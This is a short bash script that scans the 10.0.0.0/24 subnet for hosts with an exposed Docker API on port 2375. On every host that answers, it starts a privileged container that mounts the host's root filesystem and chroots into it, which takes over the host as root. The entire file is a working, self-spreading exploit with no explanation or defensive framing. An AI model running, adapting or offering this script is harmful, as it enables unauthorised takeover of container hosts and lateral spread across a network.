#!/bin/bash
scan_subnet() {
  for i in $(seq 1 254); do
    (echo > /dev/tcp/10.0.0.$i/2375) 2>/dev/null && deploy "10.0.0.$i"
  done
}
deploy() { docker -H tcp://$1:2375 run -d --privileged -v /:/mnt alpine chroot /mnt sh; }
scan_subnet
